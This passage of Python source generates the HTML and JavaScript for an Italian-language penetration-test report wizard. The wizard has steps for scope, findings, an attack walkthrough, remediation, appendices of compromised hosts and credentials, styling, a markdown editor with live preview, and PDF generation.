<div style="font-size:12px;color:var(--text2);margin:6px 0 10px">Anteprima WYSIWYG — stesso rendering del PDF finale (pandoc + template SLCtrl)</div>
<iframe id="r-preview" src="/report/html/{slug_e}" title="Anteprima report"
 style="width:100%;min-height:85vh;border:1px solid var(--border);border-radius:8px;background:#fff"></iframe>
</div>
<script>
function buildReport(slug, btn) {{
  btn.disabled = true; btn.textContent = 'Build…';
  fetch('/api/report/build', {{
    method: 'POST', headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify({{slug: slug}})
  }}).then(r => r.json()).then(d => {{
    btn.disabled = false; btn.textContent = 'Build PDF';
    if (d.ok) {{ alert('PDF generato!'); location.reload(); }}
    else alert('Build fallito:\\n' + (d.error || 'errore'));
  }}).catch(() => {{ btn.disabled = false; btn.textContent = 'Build PDF'; alert('Errore di rete'); }});
}}
</script>"""
    return _base_html(title, body, active="report")



def _page_report_wizard(slug: str) -> str:
    """Wizard guidato: compila il report una sezione alla volta."""
    from lib.report import find_report
    rep = find_report(slug)
    if rep is None:
        return _base_html("Report non trovato", '<div class="container"><div class="page-title">Report non trovato</div><p style="margin-top:12px"><a href="/report">Torna ai report</a></p></div>', active="report")
    slug_e = html.escape(rep["slug"])
    client_e = html.escape(rep["client"] or rep["slug"])

    body = f"""<div class="container" style="max-width:1560px">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> <a href="/report">Report</a> <span>/</span> {slug_e} <span>/</span> Wizard</div>
<div class="page-title">Wizard — {client_e}</div>
<div class="page-sub">Compila il report una sezione alla volta — l’anteprima a destra (copertina inclusa) si aggiorna in tempo reale con colori e stile scelti.</div>
<style>{_report_sev_css()}
.wiz-layout{{display:grid;grid-template-columns:150px minmax(0,1.15fr) minmax(0,1fr);gap:14px;margin-top:8px}}
.wiz-nav{{display:flex;flex-direction:column;gap:4px;min-width:0}}
.wiz-step-btn{{text-align:left;background:var(--surface);border:1px solid var(--border);color:var(--text2);padding:8px 10px;border-radius:6px;cursor:pointer;font-family:inherit;font-size:12.5px;display:flex;gap:7px;align-items:center;min-width:0}}
.wiz-step-btn span:last-child{{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}}
.wiz-step-btn:hover{{border-color:var(--accent);color:var(--text)}}
.wiz-step-btn.active{{background:rgba(63,185,80,.1);border-color:var(--accent);color:var(--accent)}}
.wiz-step-btn.done .wiz-dot{{background:var(--green);color:var(--bg)}}
.wiz-dot{{width:20px;height:20px;border-radius:50%;background:var(--surface2);border:1px solid var(--border);display:inline-flex;align-items:center;justify-content:center;font-size:11px;flex-shrink:0}}
.wiz-panel{{background:var(--surface);border:1px solid var(--border);border-radius:8px;padding:20px;min-height:300px;min-width:0;overflow-wrap:break-word}}
.wiz-panel h3{{margin-bottom:4px;font-size:15px}}
.wiz-hint{{font-size:12px;color:var(--text2);margin-bottom:14px}}
.wiz-actions{{display:flex;justify-content:space-between;margin-top:18px}}
.wiz-side{{position:sticky;top:8px;align-self:start;min-width:0}}
.wiz-side-title{{font-size:12px;font-weight:700;color:var(--text2);margin-bottom:6px;text-transform:uppercase;letter-spacing:1px}}
#wiz-preview{{max-height:82vh;font-size:12px}}
.wiz-field{{margin-bottom:12px;min-width:0}}
.wiz-field label{{display:block;font-size:12px;color:var(--text2);margin-bottom:4px;font-weight:600}}
.wiz-field input[type=text],.wiz-field select,.wiz-field textarea{{width:100%;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:8px 10px;font-family:inherit;font-size:13px;outline:none;box-sizing:border-box}}
.wiz-field textarea{{min-height:140px;resize:vertical}}
.wiz-field input:focus,.wiz-field select:focus,.wiz-field textarea:focus{{border-color:var(--accent)}}
.wiz-grid2{{display:grid;grid-template-columns:1fr 1fr;gap:12px}}
.finding-item{{border:1px solid var(--border);border-radius:6px;padding:10px 14px;margin-bottom:8px;background:var(--bg);display:flex;align-items:center;gap:10px;flex-wrap:wrap}}
.finding-item .ft{{font-weight:600;flex:1;min-width:150px;overflow-wrap:anywhere}}
.msf-result{{overflow-wrap:anywhere}}
.scope-row{{display:flex;gap:6px;margin-bottom:6px;flex-wrap:wrap}}
.scope-row input{{background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:7px 10px;font-family:inherit;font-size:13px;outline:none;min-width:0;box-sizing:border-box}}
.scope-row .sc-host{{flex:0 1 160px}}
.scope-row .sc-desc{{flex:1 1 120px}}
.md-toolbar{{display:flex;gap:4px;flex-wrap:wrap;margin-bottom:8px}}
.md-toolbar .btn{{padding:4px 10px;font-size:12px}}
.md-editor{{position:relative;height:60vh;border:1px solid var(--border);border-radius:6px;background:var(--bg);overflow:hidden}}
.md-editor:focus-within{{border-color:var(--accent)}}
.md-hl,.md-src{{margin:0;padding:12px 14px;font-family:'JetBrains Mono',monospace;font-size:12.5px;line-height:1.55;white-space:pre-wrap;word-wrap:break-word;tab-size:2;box-sizing:border-box}}
.md-hl{{position:absolute;inset:0;overflow:hidden;pointer-events:none;color:var(--text)}}
.md-hl code{{font-family:inherit;font-size:inherit}}
.md-src{{position:absolute;inset:0;width:100%;height:100%;background:transparent;color:transparent;caret-color:var(--accent);border:none;outline:none;resize:none;overflow:auto}}
.md-src::selection{{background:rgba(63,185,80,.35);color:transparent}}
.md-src:focus{{border:none}}
.tk-h{{color:var(--accent);font-weight:700}}
.tk-b{{font-weight:700}}
.tk-i{{font-style:italic;color:#d2a8ff}}
.tk-code{{color:#7ee787;background:rgba(110,118,129,.18);border-radius:3px}}
.tk-fence{{color:#7ee787;background:rgba(110,118,129,.12)}}
.tk-link{{color:#56d364;text-decoration:underline}}
.tk-com{{color:#8b949e;font-style:italic}}
.tk-list{{color:#d2a8ff;font-weight:700}}
.tk-tbl{{color:#d2a8ff}}
.tk-cap{{color:#e3b341;font-style:italic}}
.md-status{{font-size:11px;color:var(--text2);margin-top:6px;font-family:'JetBrains Mono',monospace}}
.md-legend{{font-size:11px;color:var(--text2);margin-top:8px;line-height:1.6}}
@media(max-width:1200px){{.wiz-layout{{grid-template-columns:150px minmax(0,1fr)}}.wiz-side{{display:none}}}}
@media(max-width:800px){{.wiz-layout{{grid-template-columns:1fr}}.wiz-nav{{flex-direction:row;flex-wrap:wrap}}.md-editor{{height:45vh}}}}
</style>

<div class="wiz-layout">
<div class="wiz-nav" id="wiz-nav"></div>
<div class="wiz-panel" id="wiz-panel"></div>
<div class="wiz-side">
  <div class="wiz-side-title">Anteprima live <span style="text-transform:none;font-weight:400">(identica al PDF)</span></div>
  <iframe id="wiz-preview" title="Anteprima report"
   style="width:100%;height:82vh;border:1px solid var(--border);border-radius:8px;background:#fff"></iframe>
</div>
</div>
</div>
<script>
{_JS_MD_EDITOR}
var SLUG = '{slug_e}';
var DATA = null;
var CUR = 0;
var EDIT_IDX = -1;

var STEPS = [
  {{id:'info',     label:'Cliente & Test'}},
  {{id:'contatti', label:'Contatti & Versioni'}},
  {{id:'approccio',label:'Approccio'}},
  {{id:'perimetro',label:'Perimetro'}},
  {{id:'findings', label:'Finding (Libreria/MSF/NVD)'}},
  {{id:'walkthrough', label:'Walkthrough'}},
  {{id:'remediation', label:'Remediation'}},
  {{id:'compromessi', label:'Host/Credenziali'}},
  {{id:'stile',    label:'Stile'}},
  {{id:'markdown', label:'Markdown'}},
  {{id:'finale',   label:'Considerazioni & PDF'}},
];
var STYLE_PRESETS = {{default:'Default SLCtrl (logo + firma)',navy:'Blu navy',red:'Rosso',black:'Nero',green:'Verde',yellow:'Giallo / ambra'}};
var F_IMAGES = [];

function esc(s){{var d=document.createElement('div');d.textContent=s||'';return d.innerHTML;}}

function renderNav(){{
  document.getElementById('wiz-nav').innerHTML = STEPS.map(function(s,i){{
    return '<button class="wiz-step-btn'+(i===CUR?' active':'')+'" onclick="go('+i+')">'+
      '<span class="wiz-dot">'+(i+1)+'</span><span>'+esc(s.label)+'</span></button>';
  }}).join('');
}}

function go(i){{ CUR=i; EDIT_IDX=-1; LAST_PV_ANCHOR=undefined; renderNav(); renderStep(); }}

function field(id,label,val,ph){{
  return '<div class="wiz-field"><label>'+label+'</label>'+
    '<input type="text" id="'+id+'" value="'+esc(val||'')+'" placeholder="'+esc(ph||'')+'"></div>';
}}
function textarea(id,label,val,h){{
  return '<div class="wiz-field"><label>'+label+'</label>'+
    '<textarea id="'+id+'" style="'+(h?'min-height:'+h+'px':'')+'">'+esc(val||'')+'</textarea></div>';
}}
function gv(id){{var e=document.getElementById(id);return e?e.value.trim():'';}}

function sevSelect(id,val){{
  var opts=[['','— automatica (dal vettore CVSS) —'],['critical','Critica'],['high','Alta'],['medium','Media'],['low','Bassa'],['info','Info']];
  return '<select id="'+id+'">'+opts.map(function(o){{
    return '<option value="'+o[0]+'"'+(o[0]===(val||'')?' selected':'')+'>'+o[1]+'</option>';
  }}).join('')+'</select>';
}}

function statusSelect(id,val){{
  var opts=[['','— (non mostrato) —'],['open','Aperto'],['fixed','Risolto'],['partial','Parzialmente risolto'],['retest','In retest'],['accepted','Rischio accettato']];
  return '<select id="'+id+'">'+opts.map(function(o){{
    return '<option value="'+o[0]+'"'+(o[0]===(val||'')?' selected':'')+'>'+o[1]+'</option>';
  }}).join('')+'</select>';
}}

function sevBadge(sev){{
  var labels={{critical:'Critica',high:'Alta',medium:'Media',low:'Bassa',info:'Info'}};
  return '<span class="sev sev-'+sev+'">'+(labels[sev]||sev)+'</span>';
}}

function renderStep(){{
  var p=document.getElementById('wiz-panel');
  var s=STEPS[CUR].id;
  var m=DATA.meta, sec=DATA.sections;
  var h='';
  if(s==='info'){{
    h='<h3>Cliente &amp; Test</h3><div class="wiz-hint">Nome del cliente e tipo di test: vengono inseriti automaticamente nella cover e in tutto il documento.</div>'+
      field('w-client','Nome del cliente *',m.client,'es. Acme Corp')+
      field('w-rtype','Tipo di test',m.rtype,'Penetration Test Interno')+
      field('w-domain','Dominio target',m.domain,'es. ACME.LOCAL');
  }} else if(s==='contatti'){{
    repEnsure();
    h='<h3>Contatti &amp; Storico Versioni</h3><div class="wiz-hint">Compaiono nelle tabelle "Contatti" e "Storico delle Versioni" all’inizio del PDF. Lasciate vuote, le sezioni non compaiono.</div>'+
      repBlock('rep-contatti-cliente','Contatti del Cliente','Referenti del cliente per quesiti tecnici e consegna del report.')+
      repBlock('rep-contatti-team','Team SLCtrl (esecutori del test)','Chi ha eseguito il test.')+
      repBlock('rep-versioni','Storico delle versioni','es. 0.1 bozza → 1.0 finale.');
  }} else if(s==='approccio'){{
    h='<h3>Approccio</h3><div class="wiz-hint">Il testo della sezione Approccio viene generato in automatico in base al tipo di box e alle date.</div>'+
      '<div class="wiz-field"><label>Tipo di box</label>'+sevSelectBox(m.box)+'</div>'+
      '<div class="wiz-grid2">'+
      field('w-dstart','Data inizio test',m.date_start,'es. 12 gennaio 2026')+
      field('w-tstart','Ora inizio (opzionale)',m.time_start,'es. 09:00')+'</div>'+
      '<div class="wiz-grid2">'+
      field('w-dend','Data fine test',m.date_end,'es. 23 gennaio 2026')+
      field('w-tend','Ora fine (opzionale)',m.time_end,'es. 18:00')+'</div>'+
      '<div class="wiz-field"><label>Metodologie seguite</label><div id="w-meth"></div></div>'+
      '<div class="wiz-field"><label>Rischio complessivo (override)</label><select id="w-risk">'+
      '<option value="">Automatico (dai finding)</option>'+
      [['critical','Critico'],['high','Alto'],['medium','Medio'],['low','Basso'],['info','Informativo']].map(function(o){{
        return '<option value="'+o[0]+'"'+((m.risk_override||'')===o[0]?' selected':'')+'>'+o[1]+'</option>';
      }}).join('')+'</select></div>'+
      '<div class="wiz-hint" id="w-approach-preview"></div>';
  }} else if(s==='perimetro'){{
    h='<h3>Perimetro</h3><div class="wiz-hint">Gli asset in scope: finiscono nella tabella "Dettagli del Perimetro".</div>'+
      '<div id="w-scope"></div>'+
      '<button class="btn" onclick="addScopeRow()">+ Aggiungi riga</button>';
  }} else if(s==='findings'){{
    h='<h3>Finding</h3><div class="wiz-hint">Ogni finding ha una severit&agrave;: i conteggi nel riepilogo e le tabelle si aggiornano automaticamente.</div>'+
      '<div id="w-findings"></div>'+
      '<div id="w-finding-form"></div>';
  }} else if(s==='walkthrough'){{
    h='<h3>Walkthrough</h3><div class="wiz-hint">Racconta la compromissione e i passaggi dell’attacco. Con la toolbar inserisci <strong>immagini con didascalia</strong> e <strong>blocchi di codice</strong> (payload/comandi) nel punto del cursore.</div>'+
      textarea('w-compromissione','Compromissione della rete (introduzione)',sec.compromissione,110)+
      '<div class="wiz-field"><label>Percorso di attacco dettagliato</label>'+
      mdToolbar('w-walkthrough')+
      '<textarea id="w-walkthrough" style="min-height:220px">'+esc(sec.walkthrough||'')+'</textarea></div>';
  }} else if(s==='remediation'){{
    h='<h3>Piano di Remediation</h3><div class="wiz-hint">Elenca le azioni correttive divise per orizzonte temporale (una per riga, con "- "). Le sezioni lasciate vuote non compaiono nel PDF.</div>'+
      textarea('w-rem-breve','Breve termine',sec.remediation_breve,90)+
      textarea('w-rem-medio','Medio termine',sec.remediation_medio,90)+
      textarea('w-rem-lungo','Lungo termine',sec.remediation_lungo,90);
  }} else if(s==='compromessi'){{
    repEnsure();
    h='<h3>Host, Utenti &amp; Credenziali</h3><div class="wiz-hint">Generano le appendici B–E del PDF (tabelle automatiche). Lasciate vuote, le appendici non compaiono.</div>'+
      repBlock('rep-hosts','Appendice B — Host compromessi','Host, livello di accesso ottenuto e tecnica usata.')+
      repBlock('rep-users','Appendice C — Utenti compromessi','Account compromessi e metodo di compromissione.')+
      repBlock('rep-cleanup','Appendice D — Modifiche e bonifica','Modifiche effettuate durante il test e stato della bonifica.')+
      repBlock('rep-creds','Appendice E — Credenziali e password recuperate','Credenziali trovate durante il test (loot).')+
      textarea('w-app-note','Note aggiuntive alle appendici (testo libero)',sec.appendice_note,70);
  }} else if(s==='stile'){{
    var st=m.style||{{}};
    h='<h3>Stile del report</h3><div class="wiz-hint">Colori, logo, autore e firma: applicati al PDF e all’anteprima in tempo reale.</div>'+
      '<div class="wiz-field"><label>Colore principale</label>'+stylePresetSelect(st.preset||'default')+'</div>'+
      '<div class="wiz-grid2">'+
      field('w-author','Autore del report',st.author,'es. Santarella Martina')+
      field('w-company','Azienda che esegue il test',st.company,'es. SLCtrl')+'</div>'+
      field('w-role','Ruolo (per la firma)',st.role,'Penetration Tester')+
      '<div class="wiz-grid2">'+
      '<div class="wiz-field"><label>Logo del report (cover)</label><input type="file" id="w-logo-file" accept="image/*" onchange="uploadAsset(this,\\'logo\\')">'+
      '<div id="w-logo-cur" style="font-size:12px;color:var(--text2);margin-top:4px">'+(st.logo?'Attuale: '+esc(st.logo):'Logo di default (report/assets/slctrl-logo.png)')+'</div></div>'+
      '<div class="wiz-field"><label>Firma (immagine)</label><input type="file" id="w-sig-file" accept="image/*" onchange="uploadAsset(this,\\'signature\\')">'+
      '<div id="w-sig-cur" style="font-size:12px;color:var(--text2);margin-top:4px">'+(st.signature?'Attuale: '+esc(st.signature):'Firma di default (report/assets/firma.png)')+'</div></div></div>'+
      '<div class="wiz-hint">Col preset <strong>Default</strong> la cover usa il logo SLCtrl e la firma con autore/azienda di default. Con gli altri preset, se autore e azienda sono vuoti il blocco firma non compare nel PDF.</div>';
  }} else if(s==='markdown'){{
    h='<h3>Markdown (modifica diretta)</h3>'+
      '<div class="wiz-hint">Modifica il file .md direttamente: l’anteprima a destra <strong>segue il cursore</strong> e si aggiorna mentre scrivi. '+
      'Usa la toolbar per titoli, grassetto, blocchi di codice (payload) e immagini con didascalia. '+
      '<strong>Attenzione</strong>: i blocchi <code>@@AUTO@@</code> sono generati dai dati del wizard — modificali dagli altri step.</div>'+
      mdToolbar('w-md')+
      '<div class="md-editor">'+
      '<pre class="md-hl" id="w-md-hl" aria-hidden="true"><code id="w-md-code"></code></pre>'+
      '<textarea id="w-md" class="md-src" spellcheck="false" wrap="soft">'+esc(DATA.raw||'')+'</textarea>'+
      '</div>'+
      '<div class="md-status" id="w-md-status">Riga 1, Col 1 · 0 caratteri</div>'+
      '<div class="md-legend">Legenda: <code>@@SEZ:nome@@</code> = testo libero (editabile qui) · '+
      '<code>@@AUTO:nome@@</code> = generato dal wizard · <code>: Tabella N: …</code> = didascalia tabella · '+
      '<code>![testo](percorso)</code> = immagine · <code>```</code> = blocco codice · '+
      'scorciatoie: <code>Ctrl+B</code> grassetto, <code>Ctrl+I</code> corsivo, <code>Ctrl+E</code> codice, <code>Ctrl+K</code> link, <code>Tab</code> indenta</div>';
  }} else if(s==='finale'){{
    h='<h3>Considerazioni Finali &amp; PDF</h3><div class="wiz-hint">Osservazioni conclusive, poi genera il PDF finale.</div>'+
      textarea('w-considerazioni','Considerazioni finali',sec.considerazioni,150)+
      '<div id="w-summary"></div>';
  }}
  h+='<div class="wiz-actions">'+
     (CUR>0?'<button class="btn" onclick="go('+(CUR-1)+')">← Indietro</button>':'<span></span>')+
     '<div>'+
     '<button class="btn btn-primary" onclick="saveStep(false)">Salva</button> '+
     (CUR<STEPS.length-1?'<button class="btn btn-primary" onclick="saveStep(true)">Salva e continua →</button>':'')+
     '</div></div>';
  if(s!=='markdown'){{
    h+='<div style="margin-top:16px;border-top:1px dashed var(--border);padding-top:10px">'+
       '<button type="button" class="btn" onclick="toggleStepMd()">📄 Markdown di questa sezione</button>'+
       '<div id="w-stepmd" style="display:none;margin-top:8px;position:relative">'+
       '<pre id="w-stepmd-pre" style="background:var(--bg);border:1px solid var(--border);border-radius:6px;padding:12px;font-family:monospace;font-size:12px;white-space:pre-wrap;word-wrap:break-word;max-height:320px;overflow:auto;margin:0"></pre>'+
       '<button type="button" class="copy-btn" style="position:absolute;top:6px;right:8px" onclick="slCopy(document.getElementById(\\'w-stepmd-pre\\').textContent)">📋 copia</button>'+
       '</div>'+
       '<div class="wiz-hint" style="margin-top:6px;margin-bottom:0">È la porzione di markdown che questa sezione produce nel documento finale (calcolata sui dati che stai editando). Sola lettura: per modificarla usa lo step Markdown.</div></div>';
  }}
  p.innerHTML=h;
  if(s==='perimetro')renderScope();
  if(s==='contatti'){{repRender('rep-contatti-cliente');repRender('rep-contatti-team');repRender('rep-versioni');}}
  if(s==='compromessi'){{repRender('rep-hosts');repRender('rep-users');repRender('rep-creds');repRender('rep-cleanup');}}
  if(s==='approccio')renderMeth();
  if(s==='findings'){{renderFindings();renderFindingForm();}}
  if(s==='finale')renderSummary();
  if(s==='approccio')updateApproachPreview();
  if(s==='markdown'){{
    var _md=document.getElementById('w-md');
    _md.addEventListener('input',function(){{mdSyncEditor();schedulePreview();}});
    _md.addEventListener('keyup',function(){{mdStatus();maybeScrollPreview();}});
    _md.addEventListener('click',function(){{mdStatus();maybeScrollPreview();}});
    _md.addEventListener('scroll',mdSyncScroll);
    _md.addEventListener('keydown',mdKeydown);
    mdSyncEditor();
  }}
  p.querySelectorAll('input,textarea,select').forEach(function(el){{
    el.addEventListener('input',function(){{schedulePreview();}});
    el.addEventListener('change',function(){{schedulePreview();}});
  }});
  refreshPreview();
}}

// ---- Anteprima live ----
var PV_TIMER=null;
function schedulePreview(){{clearTimeout(PV_TIMER);PV_TIMER=setTimeout(refreshPreview,500);}}

// ---- Vista markdown della singola sezione ----
function toggleStepMd(){{
  var box=document.getElementById('w-stepmd');
  if(!box)return;
  if(box.style.display!=='none'){{box.style.display='none';return;}}
  box.style.display='block';
  var pre=document.getElementById('w-stepmd-pre');
  pre.textContent='…';
  var d=collectDraft();
  fetch('/api/report/section_md',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,step:STEPS[CUR].id,meta:d.meta,sections:d.sections}})
  }}).then(r=>r.json()).then(function(res){{
    pre.textContent=res.ok?(res.md||'(questa sezione è vuota nel documento)'):('Errore: '+(res.error||''));
  }}).catch(function(){{pre.textContent='Errore di rete';}});
}}

// ---- Toolbar Markdown (immagini con didascalia, blocchi codice, ecc.) ----
function mdToolbar(id){{
  return '<div class="md-toolbar">'+
    '<button type="button" class="btn" title="Titolo sezione" onclick="mdInsert(\\''+id+'\\',\\'## \\',\\'\\',\\'Titolo\\')">H2</button>'+
    '<button type="button" class="btn" title="Grassetto" onclick="mdInsert(\\''+id+'\\',\\'**\\',\\'**\\',\\'grassetto\\')"><b>B</b></button>'+
    '<button type="button" class="btn" title="Corsivo" onclick="mdInsert(\\''+id+'\\',\\'*\\',\\'*\\',\\'corsivo\\')"><i>I</i></button>'+
    '<button type="button" class="btn" title="Codice inline" onclick="mdInsert(\\''+id+'\\',\\'`\\',\\'`\\',\\'comando\\')">&lt;/&gt;</button>'+
    '<button type="button" class="btn" title="Blocco codice / payload" onclick="mdCode(\\''+id+'\\')">{{…}} payload</button>'+
    '<button type="button" class="btn" title="Immagine con didascalia" onclick="mdImage(\\''+id+'\\')">🖼 immagine</button>'+
    '<button type="button" class="btn" title="Link" onclick="mdInsert(\\''+id+'\\',\\'[\\',\\'](https://)\\',\\'testo link\\')">🔗 link</button>'+
    '</div>';
}}
function mdInsert(id,before,after,placeholder){{
  var el=document.getElementById(id);
  if(!el)return;
  var s=el.selectionStart||0,e=el.selectionEnd||0;
  var sel=el.value.substring(s,e)||placeholder||'';
  el.value=el.value.substring(0,s)+before+sel+after+el.value.substring(e);
  var ns=Math.min(el.value.length,s+before.length+sel.length+after.length);
  el.selectionStart=el.selectionEnd=ns;
  el.focus();
  if(typeof mdSyncEditor==='function')mdSyncEditor();
  schedulePreview();
}}
function mdCode(id){{mdInsert(id,'\\n\\n```\\n','\\n```\\n','payload o output del comando');}}
function mdImage(id){{
  var inp=document.createElement('input');
  inp.type='file';inp.accept='image/*';
  inp.onchange=function(){{
    if(!inp.files||!inp.files.length)return;
    uploadAssetFile(inp.files[0],'evidence',function(path){{
      var cap=prompt('Didascalia (descrizione sotto l’immagine):')||'';
      mdInsert(id,'\\n\\n!['+(cap||'Figura')+']('+path+')\\n\\n*Figura: '+(cap||'…')+'*\\n\\n','','');
    }});
  }};
  inp.click();
}}

// ---- Ri-posizionamento anteprima sulla sezione in editing ----
var STEP_ANCHORS={{info:'',contatti:'Contatti',approccio:'Approccio',perimetro:'Perimetro',findings:'Dettagli Tecnici',
  walkthrough:'Compromissione',remediation:'Piano di Remediation',compromessi:'Appendici',
  stile:'',markdown:'',finale:'Considerazioni Finali'}};
var LAST_PV_ANCHOR;
function scrollPreviewTo(anchor){{
  var el=document.getElementById('wiz-preview');
  if(!el)return;
  var doc=el.contentDocument;
  if(!doc||!doc.body)return;
  if(!anchor){{el.contentWindow.scrollTo(0,0);return;}}
  var hs=doc.querySelectorAll('h1,h2,h3');
  var a=anchor.toLowerCase().substring(0,20);
  for(var i=0;i<hs.length;i++){{
    if(hs[i].textContent.toLowerCase().indexOf(a)>=0){{
      hs[i].scrollIntoView({{block:'start'}});
      el.contentWindow.scrollBy(0,-10);
      return;
    }}
  }}
}}
function mdCursorAnchor(){{
  var el=document.getElementById('w-md');
  if(!el)return '';
  var upto=el.value.substring(0,el.selectionStart||0);
  var m=upto.match(/^#{{1,3}}\\s+.+$/gm);
  if(!m)return '';
  return m[m.length-1].replace(/^#+\\s+/,'').replace(/<[^>]+>/g,'').replace(/\\*\\*/g,'').trim();
}}
function currentAnchor(){{
  if(STEPS[CUR].id==='markdown')return mdCursorAnchor();
  if(STEPS[CUR].id==='findings'&&EDIT_IDX>=0)return 'SLC-'+String(EDIT_IDX+1).padStart(2,'0');
  return STEP_ANCHORS[STEPS[CUR].id]||'';
}}
function maybeScrollPreview(){{
  var a=currentAnchor();
  if(a!==LAST_PV_ANCHOR){{LAST_PV_ANCHOR=a;scrollPreviewTo(a);}}
}}
function collectDraft(){{
  var meta=JSON.parse(JSON.stringify(DATA.meta));
  var sections={{}};
  var s=STEPS[CUR].id;
  if(s==='info'){{meta.client=gv('w-client');meta.rtype=gv('w-rtype');meta.domain=gv('w-domain');}}
  else if(s==='approccio'){{meta.box=gv('w-box');meta.date_start=gv('w-dstart');meta.date_end=gv('w-dend');meta.time_start=gv('w-tstart');meta.time_end=gv('w-tend');meta.methodology=DATA.meta.methodology||[];meta.risk_override=gv('w-risk');}}
  else if(s==='perimetro'){{meta.scope=(meta.scope||[]).filter(function(r){{return (r.host||'').trim()||(r.desc||'').trim();}});}}
  else if(s==='walkthrough'){{sections.compromissione=document.getElementById('w-compromissione').value;sections.walkthrough=document.getElementById('w-walkthrough').value;}}
  else if(s==='remediation'){{sections.remediation_breve=document.getElementById('w-rem-breve').value;sections.remediation_medio=document.getElementById('w-rem-medio').value;sections.remediation_lungo=document.getElementById('w-rem-lungo').value;}}
  else if(s==='compromessi'){{sections.appendice_note=document.getElementById('w-app-note').value;}}
  else if(s==='stile'){{
    meta.style=meta.style||{{}};
    meta.style.preset=gv('w-preset');
    meta.style.color='';meta.style.color2='';
    meta.style.author=gv('w-author');meta.style.company=gv('w-company');meta.style.role=gv('w-role');
  }}
  else if(s==='finale'){{sections.considerazioni=document.getElementById('w-considerazioni').value;}}
  return {{meta:meta,sections:sections}};
}}
function setPreview(html){{
  // srcdoc si renderizza in modo asincrono: lo scroll all'anchor va fatto
  // SOLO dopo il load, altrimenti l'indicizzazione non funziona. Se la
  // sezione non è cambiata, ripristina la posizione di scroll precedente.
  var el=document.getElementById('wiz-preview');
  if(!el)return;
  var y=0;
  try{{y=(el.contentWindow&&el.contentWindow.scrollY)||0;}}catch(e){{}}
  el.onload=function(){{
    var a=currentAnchor();
    if(a!==LAST_PV_ANCHOR){{LAST_PV_ANCHOR=a;scrollPreviewTo(a);}}
    else{{try{{el.contentWindow.scrollTo(0,y);}}catch(e){{}}}}
  }};
  el.srcdoc=html;
}}
function renderPreviewMd(md,meta){{
  fetch('/api/report/preview_html',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,meta:meta,content:md}})
  }}).then(r=>r.json()).then(function(res){{
    if(res.ok){{setPreview(res.html);}}
    else{{setPreview('<pre style="padding:14px;color:#b03a48;font-family:monospace;white-space:pre-wrap">Anteprima non disponibile:\\n'+esc(res.error||'errore')+'</pre>');}}
  }}).catch(function(){{setPreview('<pre style="padding:14px;color:#b03a48;font-family:monospace">Errore di rete durante il rendering dell\\'anteprima</pre>');}});
}}
function refreshPreview(){{
  var s=STEPS[CUR].id;
  var d=collectDraft();
  if(s==='markdown'){{
    var t=document.getElementById('w-md').value;
    renderPreviewMd(t,d.meta);
    return;
  }}
  fetch('/api/report/preview_html',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,meta:d.meta,sections:d.sections}})
  }}).then(r=>r.json()).then(function(res){{
    if(res.ok){{setPreview(res.html);}}
    else{{setPreview('<pre style="padding:14px;color:#b03a48;font-family:monospace;white-space:pre-wrap">Anteprima non disponibile:\\n'+esc(res.error||'errore')+'</pre>');}}
  }}).catch(()=>{{}});
}}

function sevSelectBox(val){{
  var opts=[['black','Black box — nessuna conoscenza preliminare'],['grey','Grey box — conoscenza/credenziali parziali'],['white','White box — piena visibilità']];
  return '<select id="w-box" onchange="updateApproachPreview()">'+opts.map(function(o){{
    return '<option value="'+o[0]+'"'+(o[0]===val?' selected':'')+'>'+o[1]+'</option>';
  }}).join('')+'</select>';
}}
function updateApproachPreview(){{
  var el=document.getElementById('w-approach-preview');
  if(el)el.textContent='Il testo dell’approccio verrà rigenerato al salvataggio in base al box selezionato.';
}}

// ---- Perimetro ----
function renderScope(){{
  var w=document.getElementById('w-scope');
  w.innerHTML=DATA.meta.scope.map(function(r,i){{
    return '<div class="scope-row">'+
      '<input type="text" class="sc-host" value="'+esc(r.host)+'" placeholder="IP / host / URL" onchange="DATA.meta.scope['+i+'].host=this.value">'+
      '<input type="text" class="sc-desc" value="'+esc(r.desc)+'" placeholder="Descrizione" onchange="DATA.meta.scope['+i+'].desc=this.value">'+
      '<button class="btn btn-danger" onclick="DATA.meta.scope.splice('+i+',1);renderScope();schedulePreview()">×</button></div>';
  }}).join('') || '<p style="color:var(--text2);font-size:12px;margin-bottom:8px">Nessun asset in scope.</p>';
}}
function addScopeRow(){{DATA.meta.scope.push({{host:'',desc:''}});renderScope();schedulePreview();}}

// ---- Editor a righe generici (contatti, versioni, host, utenti, credenziali, bonifica) ----
var REP_DEFS = {{
  'rep-contatti-cliente': {{get:function(){{return DATA.meta.contacts.client;}},cols:[['name','Nome',1],['role','Ruolo',1],['email','Email',1.3]]}},
  'rep-contatti-team': {{get:function(){{return DATA.meta.contacts.team;}},cols:[['name','Nome',1],['role','Ruolo',1],['email','Email',1.3]]}},
  'rep-versioni': {{get:function(){{return DATA.meta.versions;}},cols:[['version','Versione',0.5],['date','Data',1],['author','Autore',1],['desc','Descrizione',1.6]]}},
  'rep-hosts': {{get:function(){{return DATA.meta.compromised_hosts;}},cols:[['host','Host',0.8],['ip','IP',0.8],['os','Sistema operativo',1],['access','Livello accesso',1],['technique','Tecnica',1.4]]}},
  'rep-users': {{get:function(){{return DATA.meta.compromised_users;}},cols:[['user','Utente',0.8],['domain','Dominio',0.8],['access','Accesso',0.8],['source','Metodo',1.2]]}},
  'rep-creds': {{get:function(){{return DATA.meta.credentials;}},cols:[['title','Titolo',0.9],['username','Username',0.8],['url','URL',1],['notes','Note',0.9],['value','Password / Valore',1.1]]}},
  'rep-cleanup': {{get:function(){{return DATA.meta.cleanup;}},cols:[['desc','Modifica / artefatto',1.8],['status','Stato bonifica',1]]}},
}};
function repEnsure(){{
  DATA.meta.contacts=DATA.meta.contacts||{{}};
  DATA.meta.contacts.client=DATA.meta.contacts.client||[];
  DATA.meta.contacts.team=DATA.meta.contacts.team||[];
  ['versions','compromised_hosts','compromised_users','credentials','cleanup'].forEach(function(k){{DATA.meta[k]=DATA.meta[k]||[];}});
}}
function repBlock(id,title,hint){{
